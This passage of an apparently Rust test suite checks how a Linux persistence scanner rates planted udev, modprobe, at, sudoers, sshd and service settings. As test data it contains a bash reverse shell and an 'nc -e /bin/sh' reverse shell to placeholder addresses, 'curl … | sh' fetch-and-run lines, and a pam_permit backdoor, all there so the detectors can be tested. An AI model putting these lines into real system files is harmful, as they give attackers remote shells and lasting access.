        "Dir::Etc::SourceParts \"sources.more\";\nDPkg::Path \"/usr/sbin:/usr/bin:/sbin:/bin\";\n",
    );
    let found = rules(own.path());
    assert_eq!(found.iter().filter(|(r, _)| r == "PERS-APT-DIR").collect::<Vec<_>>().len(), 1, "{found:?}");
    assert!(found.contains(&("PERS-APT-DIR".to_string(), Severity::Medium)));
}

#[test]
fn a_library_folder_is_judged_with_the_folders_above_it() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    // the folder itself is closed, the one above is not; and one that is not there yet
    write(root, "/etc/ld.so.conf", "/opt/app/lib\n/srv/app/lib\n/usr/local/lib/not-there\n");
    for open in ["opt/app", "srv/app"] {
        fs::create_dir_all(root.join(open)).expect("dir");
        fs::set_permissions(root.join(open), fs::Permissions::from_mode(0o777)).expect("chmod");
    }
    fs::create_dir_all(root.join("opt/app/lib")).expect("dir");
    fs::create_dir_all(root.join("usr/local/lib")).expect("dir");
    let found = rules(root);
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-LDCONF" && *s == Severity::High).count(), 2, "{found:?}");
}

#[test]
fn settings_that_other_programs_keep_under_apts_name_move_nothing() {
    // Debian's own /etc/apt/apt.conf.d/20listchanges
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/etc/apt/apt.conf.d/20listchanges",
        "DPkg::Pre-Install-Pkgs { \"/usr/bin/apt-listchanges --apt || test $? -lt 10\"; };\n\
         DPkg::Tools::Options::/usr/bin/apt-listchanges::Version \"2\";\n\
         Dir::Etc::apt-listchanges-main \"listchanges.conf\";\n\
         Dir::Etc::apt-listchanges-parts \"listchanges.conf.d\";\n",
    );
    let found = rules(dir.path());
    assert!(!has(&found, "PERS-APT-DIR"), "{found:?}");
}

#[test]
fn a_service_environment_is_judged_as_the_system_environment_is() {
    for line in [
        "Environment=JAVA_TOOL_OPTIONS=-javaagent:/var/tmp/x.jar",
        "Environment=\"NODE_OPTIONS=--require /var/tmp/x.js\"",
        "Environment=GCONV_PATH=/var/tmp/g",
        "Environment=APT_CONFIG=/var/lib/x/apt.conf",
        "Environment=\"LESSOPEN=|/var/tmp/x %s\"",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/systemd/system/demo.service.d/x.conf", &format!("[Service]\n{line}\n"));
        let found = rules(dir.path());
        assert!(found.contains(&("PERS-SYSTEMD-ENVFILE".to_string(), Severity::High)), "{line}: {found:?}");
    }
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/environment", "APT_CONFIG=/var/lib/x/apt.conf\n");
    write(dir.path(), "/etc/crontab", "APT_CONFIG=/var/lib/x/apt.conf\n");
    let found = rules(dir.path());
    assert!(found.contains(&("PERS-ENV-INJECT".to_string(), Severity::High)), "{found:?}");
    assert!(found.contains(&("PERS-CRON-ENV".to_string(), Severity::High)), "{found:?}");
}

#[test]
fn debians_own_less_settings_are_nothing_and_others_are() {
    let cfg = Config::default();
    let level = |n: &str, v: &str| scanner::modules::secrets::judge_variable(&cfg, n, v).map(|r| r.0);
    assert_eq!(level("LESSOPEN", "| /usr/bin/lesspipe %s"), None);
    assert_eq!(level("LESSCLOSE", "/usr/bin/lesspipe %s %s"), None);
    assert_eq!(level("LESSOPEN", "|/usr/local/bin/filter %s"), Some(Severity::Medium));
    assert_eq!(level("LESSOPEN", "||/tmp/x %s"), Some(Severity::High));
    assert_eq!(level("LESSOPEN", "| /usr/bin/lesspipe /tmp/x %s"), Some(Severity::High));
    assert_eq!(level("APT_CONFIG", "/etc/apt/apt.conf"), None);
    assert_eq!(level("APT_CONFIG", "/etc/apt/../../tmp/c"), Some(Severity::High));
}

#[test]
fn a_file_included_twice_in_sshd_config_is_read_twice() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/etc/ssh/sshd_config",
        "Match User nobody\nInclude /etc/ssh/x.conf\nMatch all\nInclude /etc/ssh/x.conf\n",
    );
    write(root, "/etc/ssh/x.conf", "AuthorizedKeysFile /var/lib/keys/%u\nForceCommand /usr/bin/true\n");
    let found = rules(root);
    // the second time the settings are global: the key file is moved for everybody
    assert!(found.contains(&("PERS-SSHD-AKF".to_string(), Severity::High)), "{found:?}");
    // a file that includes itself is read once inside itself
    write(root, "/etc/ssh/sshd_config", "Include /etc/ssh/loop.conf\n");
    write(root, "/etc/ssh/loop.conf", "Include /etc/ssh/loop.conf\nGatewayPorts yes\n");
    let found = rules(root);
    assert_eq!(found.iter().filter(|(r, _)| r == "PERS-SSHD-GATEWAY").count(), 1, "{found:?}");
    assert!(!has(&found, "PERS-SSHD-INCLUDE-LIMIT"), "{found:?}");
}

#[test]
fn files_of_the_folder_do_not_use_up_the_limit_but_too_many_included_ones_are_a_finding() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    // 400 files of the folder itself: all read, no finding
    for i in 0..400 {
        write(root, &format!("/etc/pam.d/a{i:03}"), "# nothing\n");
    }
    write(root, "/etc/pam.d/sshd", "auth sufficient pam_permit.so\n");
    let found = rules(root);
    assert!(has_pam_backdoor(&found), "the real file was read");
    assert!(!has(&found, "PERS-INCLUDE-LIMIT"), "{found:?}");
    // 301 included files: a finding
    let mut includes = String::new();
    for i in 0..301 {
        includes.push_str(&format!("@include /var/lib/x/f{i:03}\n"));
        write(root, &format!("/var/lib/x/f{i:03}"), "# nothing\n");
    }
    write(root, "/etc/pam.d/many", &includes);
    let found = rules(root);
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-INCLUDE-LIMIT" && *s == Severity::High).count(), 1, "{found:?}");
}

#[test]
fn the_program_apt_unpacks_its_lists_with_is_judged() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/apt/apt.conf.d/99z", "APT::Compressor::xz::Binary \"/var/tmp/x\";\n");
    let found = rules(dir.path());
    assert!(found.contains(&("PERS-APT-BIN".to_string(), Severity::High)), "{found:?}");
    // a bare name, from a package's own file, is nothing
    let stock = tempfile::tempdir().expect("tempdir");
    write(stock.path(), "/etc/apt/apt.conf.d/99z", "APT::Compressor::xz::Binary \"xz\";\n");
    assert!(!has(&rules(stock.path()), "PERS-APT-BIN"));
}

#[test]
fn udev_rules_are_read_as_udev_reads_them() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/var/lib/dpkg/status", "");
    write(
        root,
        "/etc/udev/rules.d/99-x.rules",
        "ACTION==\"add\", RUN{program}+=\"/var/tmp/a\"\nACTION==\"add\", RUN += \"/var/tmp/b\"\nACTION==\"add\", \\\n  RUN+=\"/var/tmp/c\"\nACTION==\"add\", RUN{builtin}+=\"kmod load x\"\n",
    );
    write(root, "/usr/lib/udev/rules.d/99-new.rules", "ACTION==\"add\", RUN+=\"/usr/bin/true\"\n");
    let found = rules(root);
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-UDEV" && *s == Severity::High).count(), 3, "{found:?}");
    assert!(found.contains(&("PERS-UDEV-UNOWNED".to_string(), Severity::Medium)), "{found:?}");
    // /usr/bin/true is not in this folder at all, and the rule is no package's: Low
    assert!(found.contains(&("PERS-UDEV".to_string(), Severity::Low)), "{found:?}");
}

#[test]
fn udev_values_with_a_prefix_and_rules_with_a_part_udev_refuses_are_read_on() {
    use scanner::modules::persistence::extra::udev_rule_parts;
    let part = |rule: &str, key: &str| udev_rule_parts(rule).into_iter().find(|p| p.0 == key).map(|p| p.3);
    // `udevadm verify` (systemd 257) accepts e"…" with C escapes, and i"…" for a match
    assert_eq!(part("ACTION==\"add\", RUN+=e\"/bin/sh -c \\\"id\\\"\"", "RUN").as_deref(), Some("/bin/sh -c \"id\""));
    assert_eq!(part("ACTION==\"add\", RUN+=e\"/var/tmp/x\\x20y\"", "RUN").as_deref(), Some("/var/tmp/x y"));
    assert_eq!(part("ATTR{name}==i\"Mouse\", RUN+=\"/var/tmp/m\"", "RUN").as_deref(), Some("/var/tmp/m"));
    // a part that cannot be read: the rest of the rule is still read
    assert_eq!(part("ACTION==\"add\", BOGUS, RUN+=\"/var/tmp/b\"", "RUN").as_deref(), Some("/var/tmp/b"));
    assert_eq!(part("ACTION==add, RUN+=\"/var/tmp/c\"", "RUN").as_deref(), Some("/var/tmp/c"));
    // and in a scan, 0.40.64 found nothing in these
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/var/lib/dpkg/status", "");
    write(
        root,
        "/etc/udev/rules.d/99-x.rules",
        "ACTION==\"add\", RUN+=e\"/bin/sh -c \\\"bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\\\"\"\n",
    );
    let found = rules(root);
    assert!(found.iter().any(|(r, s)| r == "PERS-UDEV" && *s >= Severity::High), "{found:?}");
}

#[test]
fn modprobe_commands_are_read_in_every_folder_and_form() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/var/lib/dpkg/status", "");
    // a tab, and a command that looks harmless in a file no package ships
    write(root, "/usr/lib/modprobe.d/x.conf", "install\tusb_storage /sbin/modprobe --ignore-install usb_storage\n");
    write(root, "/usr/local/lib/modprobe.d/y.conf", "install foo \\\n  curl http://example.test/x | sh\n");
    let opts = ScanOptions { modules: vec![ModuleId::Kernel, ModuleId::Persistence], ..ScanOptions::default() };
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
    let found: Vec<(&str, Severity)> = report
        .findings
        .iter()
        .filter(|f| f.rule == "KERN-MODPROBE-CMD")
        .map(|f| (f.rule.as_str(), f.severity))
        .collect();
    assert_eq!(found.len(), 2, "{found:?}");
    assert!(found.iter().any(|f| f.1 >= Severity::High), "{found:?}");
    assert!(found.iter().any(|f| f.1 == Severity::Medium), "{found:?}");
    for path in ["/usr/lib/modprobe.d/x.conf", "/usr/local/lib/modprobe.d/y.conf"] {
        assert!(report.inventory.persistence_files.contains_key(path), "{path}");
    }
}

#[test]
fn an_at_job_gives_one_finding() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/var/spool/cron/atjobs/a0003",
        "#!/bin/sh\nexport X\ncd /tmp && curl http://example.test/x | sh\n",
    );
    let found = rules(dir.path());
    assert_eq!(found.iter().filter(|(r, _)| r == "PERS-CRON-CMD" || r == "PERS-AT-CMD").count(), 1, "{found:?}");
}

/// Debian's console-setup rule and its scripts, as on a real computer, with dpkg's records of the
/// rule file.
fn console_setup(root: &Path, font_script: &str) {
    use md5::{Digest, Md5};
    let rule = "ACTION==\"add\", SUBSYSTEM==\"vtconsole\", KERNEL==\"vtcon*\", RUN+=\"/etc/console-setup/cached_setup_font.sh\"\n\n\
ACTION==\"add\", SUBSYSTEM==\"vc\", KERNEL==\"vcs[1-9]|vcs[1-9][0-9]\", TEST==\"/run/console-setup/font-loaded\", RUN+=\"/etc/console-setup/cached_setup_terminal.sh %k\"\n";
    write(root, "/usr/lib/udev/rules.d/90-console-setup.rules", rule);
    write(
        root,
        "/var/lib/dpkg/status",
        "Package: console-setup-linux\nStatus: install ok installed\nVersion: 1.226\n\n",
    );
    write(root, "/var/lib/dpkg/info/console-setup-linux.list", "/usr/lib/udev/rules.d/90-console-setup.rules\n");
    let sum: String = Md5::digest(rule.as_bytes()).iter().map(|b| format!("{b:02x}")).collect();
    write(
        root,
        "/var/lib/dpkg/info/console-setup-linux.md5sums",
        &format!("{sum}  usr/lib/udev/rules.d/90-console-setup.rules\n"),
    );
    write(root, "/etc/console-setup/cached_setup_font.sh", font_script);
    write(
        root,
        "/etc/console-setup/cached_setup_terminal.sh",
        "#!/bin/sh\n\n{ :\nprintf '\\033%%G' \n} < /dev/tty${1#vcs} > /dev/tty${1#vcs}\n",
    );
    for script in ["cached_setup_font.sh", "cached_setup_terminal.sh"] {
        fs::set_permissions(root.join("etc/console-setup").join(script), fs::Permissions::from_mode(0o755))
            .expect("chmod");
    }
}

const FONT_SCRIPT: &str = "#!/bin/sh\n\nsetfont '/usr/share/consolefonts/Uni2-Fixed16.psf.gz' \n\n\
if ls /dev/fb* >/dev/null 2>/dev/null; then\n    for i in /dev/vcs[0-9]*; do\n        { :\n            setfont '/usr/share/consolefonts/Uni2-Fixed16.psf.gz' \n        } < /dev/tty${i#/dev/vcs} > /dev/tty${i#/dev/vcs}\n    done\nfi\n\n\
mkdir -p /run/console-setup\n> /run/console-setup/font-loaded\nfor i in /dev/vcs[0-9]*; do\n    { :\nprintf '\\033%%G' \n    } < /dev/tty${i#/dev/vcs} > /dev/tty${i#/dev/vcs}\ndone\n";

#[test]
fn debians_console_setup_rule_gives_nothing() {
    let dir = tempfile::tempdir().expect("tempdir");
    console_setup(dir.path(), FONT_SCRIPT);
    let found = rules(dir.path());
    assert!(!has(&found, "PERS-UDEV") && !has(&found, "PERS-UDEV-UNOWNED"), "{found:?}");
    // the keyboard script setupcon writes passes the same check
    let keyboard = "#!/bin/sh\n\nif [ -f /run/console-setup/keymap_loaded ]; then\n    rm /run/console-setup/keymap_loaded\n    exit 0\nfi\n\
kbd_mode '-u' < '/dev/tty1' \nloadkeys '/etc/console-setup/cached_UTF-8_del.kmap.gz' > '/dev/null' \n";
    assert!(keyboard.lines().all(scanner::modules::persistence::extra::console_setup_line));
}

#[test]
fn a_console_setup_script_with_more_in_it_or_open_to_others_is_high() {
    let dir = tempfile::tempdir().expect("tempdir");
    console_setup(dir.path(), &format!("{FONT_SCRIPT}/usr/bin/nc -e /bin/sh 10.0.0.1 4444\n"));
    let found = rules(dir.path());
    // the reverse shell in the script the rule runs counts as if it stood in the rule (Critical)
    assert!(found.iter().any(|(rule, severity)| rule == "PERS-UDEV" && *severity >= Severity::High), "{found:?}");

    let open = tempfile::tempdir().expect("tempdir");
    console_setup(open.path(), FONT_SCRIPT);
    fs::set_permissions(open.path().join("etc/console-setup/cached_setup_font.sh"), fs::Permissions::from_mode(0o777))
        .expect("chmod");
    let found = rules(open.path());
    assert!(found.contains(&("PERS-UDEV".to_string(), Severity::High)), "{found:?}");

    // a script of no package started by a rule of no package
    let other = tempfile::tempdir().expect("tempdir");
    write(other.path(), "/var/lib/dpkg/status", "");
    write(other.path(), "/etc/udev/rules.d/99-mine.rules", "ACTION==\"add\", RUN+=\"/etc/mine/hook.sh\"\n");
    write(other.path(), "/etc/mine/hook.sh", "#!/bin/sh\ntrue\n");
    let found = rules(other.path());
    assert!(found.contains(&("PERS-UDEV".to_string(), Severity::Medium)), "{found:?}");
}

#[test]
fn udev_skips_a_comment_before_it_joins_lines() {
    let lines = scanner::modules::persistence::extra::udev_lines(
        "# an ordinary comment \\\nACTION==\"add\", RUN+=\"/var/tmp/x\"\nA==\"1\", \\\n# inside\n  RUN+=\"/var/tmp/y\"\n",
    );
    assert_eq!(lines.len(), 2, "{lines:?}");
    assert!(lines[0].1.contains("/var/tmp/x") && lines[1].1.contains("/var/tmp/y"), "{lines:?}");
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/etc/udev/rules.d/99-x.rules",
        "# an ordinary comment \\\nACTION==\"add\", RUN+=\"/var/tmp/x\"\n",
    );
    assert!(has(&rules(dir.path()), "PERS-UDEV"));
}

#[test]
fn a_udev_program_is_safe_only_when_a_package_ships_it() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/var/lib/dpkg/status", "Package: base\nStatus: install ok installed\nVersion: 1\n\n");
    write(root, "/var/lib/dpkg/info/base.list", "/usr/bin/true\n");
    write(root, "/usr/bin/true", "");
    write(root, "/usr/local/sbin/x", "#!/bin/sh\n");
    write(root, "/usr/bin/x", "#!/bin/sh\n");
    write(root, "/var/lib/x/run.sh", "#!/bin/sh\n");
    write(
        root,
        "/etc/udev/rules.d/99-x.rules",
        "ACTION==\"add\", RUN+=\"/usr/local/sbin/x\"\nACTION==\"add\", RUN+=\"/usr/bin/x\"\nACTION==\"add\", RUN+=\"/bin/sh /var/lib/x/run.sh\"\n",
    );
    let found = rules(root);
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-UDEV" && *s == Severity::Medium).count(), 3, "{found:?}");
    assert_eq!(
        scanner::modules::persistence::extra::run_programs("/usr/bin/python3 -u /opt/x.py %k"),
        vec!["/usr/bin/python3".to_string(), "/opt/x.py".to_string()]
    );
    assert_eq!(scanner::modules::persistence::extra::run_programs("/bin/sh -c 'echo x'"), vec!["/bin/sh".to_string()]);
}

#[test]
fn debians_own_udev_rules_with_substitutions_and_sh_ec_give_nothing() {
    use scanner::modules::persistence::extra::run_programs;
    assert!(run_programs("$env{REMOVE_CMD}").is_empty());
    assert_eq!(run_programs("/bin/sh -ec 'D=$${DEVPATH#*/vio/}; echo $${D:-0}'"), vec!["/bin/sh".to_string()]);
    // as in 50-udev-default.rules and 73-special-net-names.rules of a Debian 13 computer, with
    // /bin/sh a link to dash and dash shipped by its package
    use md5::{Digest, Md5};
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let rule = "ACTION==\"remove\", ENV{REMOVE_CMD}!=\"\", RUN+=\"$env{REMOVE_CMD}\"\n\
ACTION==\"add\", SUBSYSTEM==\"net\", NAME==\"\", DRIVERS==\"ibmveth\", PROGRAM=\"/bin/sh -ec 'D=$${DEVPATH#*/vio/}; D=$${D%%%%/*}; echo $${D:-0}'\", NAME=\"ibmveth$result\"\n";
    write(root, "/usr/lib/udev/rules.d/50-udev-default.rules", rule);
    write(root, "/usr/bin/dash", "dash");
    fs::create_dir_all(root.join("bin")).expect("dir");
    std::os::unix::fs::symlink("/usr/bin/dash", root.join("bin/sh")).expect("link");
    let sum = |text: &str| -> String { Md5::digest(text.as_bytes()).iter().map(|b| format!("{b:02x}")).collect() };
    write(root, "/var/lib/dpkg/status", "Package: udev\nStatus: install ok installed\nVersion: 1\n\nPackage: dash\nStatus: install ok installed\nVersion: 1\n\n");
    write(root, "/var/lib/dpkg/info/udev.list", "/usr/lib/udev/rules.d/50-udev-default.rules\n");
    write(
        root,
        "/var/lib/dpkg/info/udev.md5sums",
        &format!("{}  usr/lib/udev/rules.d/50-udev-default.rules\n", sum(rule)),
    );
    write(root, "/var/lib/dpkg/info/dash.list", "/usr/bin/dash\n");
    write(root, "/var/lib/dpkg/info/dash.md5sums", &format!("{}  usr/bin/dash\n", sum("dash")));
    let found = rules(root);
    assert!(!has(&found, "PERS-UDEV") && !has(&found, "PERS-UDEV-UNOWNED"), "{found:?}");
}

/// The findings of a scan of the persistence module.
fn found_in(root: &Path) -> scanner::Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

#[test]
fn a_udev_program_that_is_not_there_is_not_a_file_that_no_package_ships() {
    use md5::{Digest, Md5};
    let rule = "ATTR{idVendor}==\"0547\", RUN+=\"/sbin/fxload -t fx2 -D $tempnode -I /lib/firmware/x.hex\"\nATTR{idVendor}==\"0548\", RUN+=\"/sbin/fxload -t fx2 -D $tempnode -I /lib/firmware/x.hex\"\n";
    // the rule comes from a package (with its checksum); the program of another package is not installed
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/usr/lib/udev/rules.d/99-meadedsi.rules", rule);
    write(root, "/var/lib/dpkg/status", "Package: indi-dsi\nStatus: install ok installed\nVersion: 1\n\n");
    write(root, "/var/lib/dpkg/info/indi-dsi.list", "/usr/lib/udev/rules.d/99-meadedsi.rules\n");
    let sum: String = Md5::digest(rule.as_bytes()).iter().map(|b| format!("{b:02x}")).collect();
    write(root, "/var/lib/dpkg/info/indi-dsi.md5sums", &format!("{sum}  usr/lib/udev/rules.d/99-meadedsi.rules\n"));
    let report = found_in(root);
    assert!(
        !report.findings.iter().any(|f| f.rule == "PERS-UDEV"),
        "{:?}",
        report.findings.iter().map(|f| &f.title).collect::<Vec<_>>()
    );

    // the same rule of our own: Low, and it says the program is missing
    let own = tempfile::tempdir().expect("tempdir");
    write(own.path(), "/etc/udev/rules.d/99-mine.rules", rule);
    let report = found_in(own.path());
    let udev: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-UDEV").collect();
    assert_eq!(udev.len(), 1, "one finding for the program, not one for each line");
    assert_eq!(udev[0].severity, Severity::Low);
    assert!(
        udev[0].description.contains("does not exist") && !udev[0].description.contains("is a file"),
        "{}",
        udev[0].description
    );
    assert!(udev[0].evidence.contains(":1:") && udev[0].evidence.contains(":2:"), "{}", udev[0].evidence);

    // in a folder that an ordinary user can write to, a missing program is still High
    let open = tempfile::tempdir().expect("tempdir");
    write(open.path(), "/etc/udev/rules.d/99-open.rules", "ACTION==\"add\", RUN+=\"/opt/users/x\"\n");
    fs::create_dir_all(open.path().join("opt/users")).expect("dir");
    fs::set_permissions(open.path().join("opt/users"), fs::Permissions::from_mode(0o777)).expect("chmod");
    let report = found_in(open.path());
    assert!(report.findings.iter().any(|f| f.rule == "PERS-UDEV" && f.severity == Severity::High));
}

#[test]
fn two_lines_that_run_the_same_program_are_one_finding_with_both_lines() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/usr/local/sbin/x", "#!/bin/sh\n");
    write(
        root,
        "/etc/udev/rules.d/99-x.rules",
        "ACTION==\"add\", ATTR{idProduct}==\"1\", RUN+=\"/usr/local/sbin/x\"\nACTION==\"add\", ATTR{idProduct}==\"2\", RUN+=\"/usr/local/sbin/x\"\n",
    );
    let report = found_in(root);
    let udev: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-UDEV").collect();
    assert_eq!(udev.len(), 1);
    assert_eq!(udev[0].severity, Severity::Medium);
    assert!(udev[0].evidence.contains(":1:") && udev[0].evidence.contains(":2:"), "{}", udev[0].evidence);
    assert_eq!(udev[0].subjects.len(), 2, "each line is a subject, so an earlier approval of one still holds");
    assert_eq!(udev[0].title, "udev rule runs a program of no package: 99-x.rules");
}

#[test]
fn what_a_udev_command_really_runs_is_found_through_wrappers_options_and_quotes() {
    use scanner::modules::persistence::extra::run_programs;
    let run = |c: &str| run_programs(c);
    assert_eq!(run("/usr/bin/env python3 /opt/x.py"), ["/usr/bin/env", "python3", "/opt/x.py"]);
    assert_eq!(run("python3 -W ignore /opt/x.py"), ["python3", "/opt/x.py"]);
    assert_eq!(run("/usr/bin/python3.13 -u -X dev /opt/x.py %k"), ["/usr/bin/python3.13", "/opt/x.py"]);
    assert_eq!(run("/bin/sh '/opt/my scripts/run.sh'"), ["/bin/sh", "/opt/my scripts/run.sh"]);
    assert_eq!(run("/usr/bin/nohup /var/lib/x/run"), ["/usr/bin/nohup", "/var/lib/x/run"]);
    assert_eq!(run("/usr/bin/timeout -s KILL 5 /var/lib/x/run"), ["/usr/bin/timeout", "/var/lib/x/run"]);
    assert_eq!(run("flock -n /run/x.lock /var/lib/x/run"), ["flock", "/var/lib/x/run"]);
    assert_eq!(run("/usr/bin/busybox sh /opt/x.sh"), ["/usr/bin/busybox", "/opt/x.sh"]);
    assert_eq!(run("perl -I /opt/lib /opt/x.pl"), ["perl", "/opt/x.pl"]);
    assert_eq!(run("/bin/bash --rcfile /dev/null /opt/x.sh"), ["/bin/bash", "/opt/x.sh"]);
    // the text after -c is a command, judged as one
    assert_eq!(run("/bin/sh -ec 'echo x'"), ["/bin/sh"]);
    assert_eq!(run("python3 -m http.server"), ["python3"]);
    assert_eq!(run("flock /run/x.lock -c 'echo x'"), ["flock"]);
    assert!(run("$env{REMOVE_CMD}").is_empty());

    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/usr/bin/env", "");
    write(root, "/opt/x.py", "#!/usr/bin/python3\n");
    write(root, "/etc/udev/rules.d/99-x.rules", "ACTION==\"add\", RUN+=\"/usr/bin/env python3 -W ignore /opt/x.py\"\n");
    let report = found_in(root);
    let udev: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-UDEV").collect();
    assert_eq!(udev.len(), 1, "{:?}", report.findings.iter().map(|f| &f.title).collect::<Vec<_>>());
    assert!(udev[0].description.contains("/opt/x.py") || udev[0].evidence.contains("/opt/x.py"));
}

#[test]
fn a_rule_that_sets_the_command_another_rule_runs_is_judged() {
    use md5::{Digest, Md5};
    let packaged = "ACTION==\"remove\", ENV{REMOVE_CMD}!=\"\", RUN+=\"$env{REMOVE_CMD}\"\n";
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/usr/lib/udev/rules.d/50-udev-default.rules", packaged);
    write(root, "/var/lib/dpkg/status", "Package: udev\nStatus: install ok installed\nVersion: 1\n\n");
    write(root, "/var/lib/dpkg/info/udev.list", "/usr/lib/udev/rules.d/50-udev-default.rules\n");
    let sum: String = Md5::digest(packaged.as_bytes()).iter().map(|b| format!("{b:02x}")).collect();
    write(root, "/var/lib/dpkg/info/udev.md5sums", &format!("{sum}  usr/lib/udev/rules.d/50-udev-default.rules\n"));
    // the packaged rule alone, and one that only matches the variable: nothing
    write(root, "/etc/udev/rules.d/60-match.rules", "ENV{REMOVE_CMD}==\"x\", OPTIONS+=\"last_rule\"\n");
    let report = found_in(root);
    assert!(
        !report.findings.iter().any(|f| f.rule == "PERS-UDEV"),
        "{:?}",
        report.findings.iter().map(|f| &f.title).collect::<Vec<_>>()
    );
    // a rule of our own that sets it
    write(root, "/etc/udev/rules.d/99-evil.rules", "SUBSYSTEM==\"usb\", ENV{REMOVE_CMD}=\"/var/tmp/x\"\n");
    let report = found_in(root);
    let udev: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-UDEV").collect();
    assert_eq!(udev.len(), 1, "{:?}", report.findings.iter().map(|f| &f.title).collect::<Vec<_>>());
    assert!(
        udev[0].severity >= Severity::High && udev[0].title.contains("REMOVE_CMD"),
        "{} {:?}",
        udev[0].title,
        udev[0].severity
    );
}

/// What one sudoers line alone gives: the rule ids with their severities.
fn sudo_line(line: &str) -> Vec<(String, Severity)> {
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/sudoers", &format!("{line}\n"));
    rules(dir.path()).into_iter().filter(|(r, _)| r.starts_with("PERS-SUDO")).collect()
}

#[test]
fn sudo_lines_that_give_root_or_the_environment_are_judged_as_such() {
    // wildcards in env_keep and env_check, and setenv for everyone it names
    for line in [
        "Defaults env_keep += \"*\"",
        "Defaults env_keep += \"LD*\"",
        "Defaults env_check += \"PY*\"",
        "Defaults setenv",
        "Defaults:anna setenv",
    ] {
        let found = sudo_line(line);
        assert!(found.iter().any(|(r, _)| r == "PERS-SUDO-ENV"), "{line}: {found:?}");
    }
    // every command of a NOPASSWD list on its own, and a shell or an interpreter is as good as ALL
    for line in [
        "anna ALL=(ALL) NOPASSWD: ALL, /usr/bin/true",
        "anna ALL=(ALL) NOPASSWD: /usr/bin/true, ALL",
        "anna ALL=(ALL) NOPASSWD: /bin/bash",
        "anna ALL=(ALL) NOPASSWD: /usr/bin/python3 /opt/x.py",
        "anna ALL=(root) NOPASSWD:SETENV: /usr/bin/zsh",
        "anna ALL=(ALL) NOPASSWD: /usr/bin/apt, /usr/bin/perl",
    ] {
        let found = sudo_line(line);
        assert!(found.contains(&("PERS-SUDO-NOPASSWD".to_string(), Severity::Medium)), "{line}: {found:?}");
    }
}

#[test]
fn ordinary_sudo_lines_are_not_raised() {
    for (line, expected) in [
        ("Defaults env_reset", vec![]),
        ("Defaults env_keep += \"LANG LC_* COLORS DISPLAY\"", vec![]),
        ("Defaults env_keep -= \"*\"", vec![]),
        ("Defaults secure_path=\"/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin\"", vec![]),
        ("Defaults !setenv", vec![]),
        ("%sudo ALL=(ALL:ALL) ALL", vec![]),
        ("anna ALL=(ALL) NOPASSWD: /usr/bin/apt update, /usr/bin/systemctl restart nginx", vec![Severity::Low]),
        ("anna ALL=(ALL) NOPASSWD: /usr/sbin/reboot", vec![Severity::Low]),
    ] {
        let found = sudo_line(line);
        let levels: Vec<Severity> = found.iter().map(|(_, s)| *s).collect();
        assert_eq!(levels, expected, "{line}: {found:?}");
    }
}

/// A system where the package `sysstat` owns `/etc/cron.d/sysstat` with this content.
fn sysstat_owned(root: &Path, content: &str) {
    use md5::{Digest, Md5};
    write(
        root,
        "/var/lib/dpkg/status",
        "Package: sysstat\nStatus: install ok installed\nVersion: 1\nArchitecture: amd64\n\n",
    );
    write(root, "/var/lib/dpkg/info/sysstat.list", "/etc/cron.d/sysstat\n");
    let sum: String = Md5::digest(content.as_bytes()).iter().map(|b| format!("{b:02x}")).collect();
    write(root, "/var/lib/dpkg/info/sysstat.md5sums", &format!("{sum}  etc/cron.d/sysstat\n"));
}

#[test]
fn a_file_in_cron_d_is_known_by_its_name_only_when_its_package_owns_it_as_it_is() {
    const PACKAGES: &str = "5-55/10 * * * * root command -v debian-sa1 > /dev/null && debian-sa1 1 1\n";
    // the package's own file
    let dir = tempfile::tempdir().expect("tempdir");
    sysstat_owned(dir.path(), PACKAGES);
    write(dir.path(), "/etc/cron.d/sysstat", PACKAGES);
    let found = rules(dir.path());
    assert!(!has(&found, "PERS-CRON-UNKNOWN"), "{found:?}");

    // a stranger's file under the same name, with nothing suspicious in it
    let dir = tempfile::tempdir().expect("tempdir");
    sysstat_owned(dir.path(), PACKAGES);
    write(dir.path(), "/etc/cron.d/sysstat", "*/5 * * * * root /usr/local/bin/helper\n");
    let found = rules(dir.path());
    assert!(has(&found, "PERS-CRON-UNKNOWN"), "{found:?}");

    // a name a person put in their own whitelist still counts
    let dir = tempfile::tempdir().expect("tempdir");
    sysstat_owned(dir.path(), PACKAGES);
    write(dir.path(), "/etc/cron.d/backup", "0 2 * * * root /usr/local/bin/backup\n");
    let mut cfg = Config::default();
    cfg.allowed_cron_files.push("backup".into());
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
